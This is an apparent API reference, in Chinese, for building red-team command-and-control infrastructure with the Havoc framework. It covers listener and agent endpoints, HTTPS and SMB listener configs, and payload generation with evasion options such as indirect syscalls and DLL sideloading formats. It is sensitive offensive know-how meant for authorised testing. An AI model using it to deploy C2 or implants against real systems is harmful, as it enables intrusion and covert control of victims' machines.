# API 参考：使用 Havoc 构建红队 C2 基础设施

> 仅用于授权渗透测试和实验室环境。

## Havoc 团队服务器 API
```
Base URL: https://{teamserver}:{port}/api/
Authorization: Bearer {token}
```

## 监听器端点
| 方法 | 端点 | 描述 |
|--------|----------|-------------|
| GET | `/api/listeners` | 列出活跃监听器 |
| POST | `/api/listeners` | 创建新监听器 |
| DELETE | `/api/listeners/{name}` | 删除监听器 |

## 代理（Demon）端点
| 方法 | 端点 | 描述 |
|--------|----------|-------------|
| GET | `/api/agents` | 列出已连接的代理 |
| POST | `/api/agents/{id}/command` | 向代理下发任务 |
| GET | `/api/agents/{id}/output` | 获取任务输出 |

## HTTPS 监听器配置
```json
{
  "name": "https-c2",
  "protocol": "Https",
  "host": "0.0.0.0",
  "port": 443,
  "hosts": ["c2.example.com"],
  "secure": true,
  "user_agent": "Mozilla/5.0 ..."
}
```

## SMB 监听器配置
```json
{
  "name": "smb-pivot",
  "protocol": "Smb",
  "pipe_name": "\\\\.\\pipe\\mojo_ipc"
}
```

## 载荷生成
```json
POST /api/payloads/generate
{
  "listener": "https-c2",
  "arch": "x64",
  "format": "exe",
  "config": {
    "sleep": 5,
    "jitter": 20,
    "indirect_syscalls": true,
    "sleep_technique": "WaitForSingleObjectEx"
  }
}
```

## 载荷格式
| 格式 | 描述 |
|--------|-------------|
| `exe` | Windows PE 可执行文件 |
| `dll` | DLL 侧加载 |
| `shellcode` | 原始 shellcode |
| `service_exe` | Windows 服务二进制文件 |

## 代理属性
| 字段 | 描述 |
|-------|-------------|
| `agent_id` | 唯一标识符 |
| `hostname` | 目标主机名 |
| `username` | 运行用户上下文 |
| `os` | 操作系统 |
| `process_name` | 宿主进程 |
| `pid` | 进程 ID |
| `sleep` | 回调间隔（秒） |
| `last_callback` | 最后签到时间 |
